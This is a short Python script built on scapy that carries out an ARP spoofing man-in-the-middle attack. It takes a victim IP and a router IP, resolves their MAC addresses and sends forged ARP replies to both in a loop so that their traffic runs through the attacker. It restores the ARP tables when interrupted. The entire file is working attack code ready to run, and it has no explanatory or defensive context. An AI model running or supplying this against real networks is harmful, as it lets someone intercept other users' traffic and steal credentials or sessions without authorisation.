from scapy.all import *
import sys
import time

def arp_spoof(dest_ip, dest_mac, source_ip):
    packet = ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip)
    send(packet, verbose=False)

def arp_restore(dest_ip, dest_mac, source_ip, source_mac):
    packet = ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac)
    send(packet, count=4, verbose=False)

def main():
    if len(sys.argv) != 3:
        print(f"Usage: python {sys.argv[0]} <victim_ip> <router_ip>")
        sys.exit(1)

    victim_ip = sys.argv[1]
    router_ip = sys.argv[2]

    victim_mac = getmacbyip(victim_ip)
    router_mac = getmacbyip(router_ip)

    if victim_mac is None or router_mac is None:
        print("Could not find MAC addresses. Check the IPs and ensure they are on the same network.")
        sys.exit(1)

    try:
        print("Sending spoofed ARP packets... [Press CTRL+C to stop]")
        while True:
            arp_spoof(victim_ip, victim_mac, router_ip)
            arp_spoof(router_ip, router_mac, victim_ip)
            time.sleep(2)
    except KeyboardInterrupt:
        print("\nRestoring ARP tables...")
        arp_restore(router_ip, router_mac, victim_ip, victim_mac)
        arp_restore(victim_ip, victim_mac, router_ip, router_mac)
        print("ARP tables restored. Exiting.")

if __name__ == "__main__":
    main()
    #git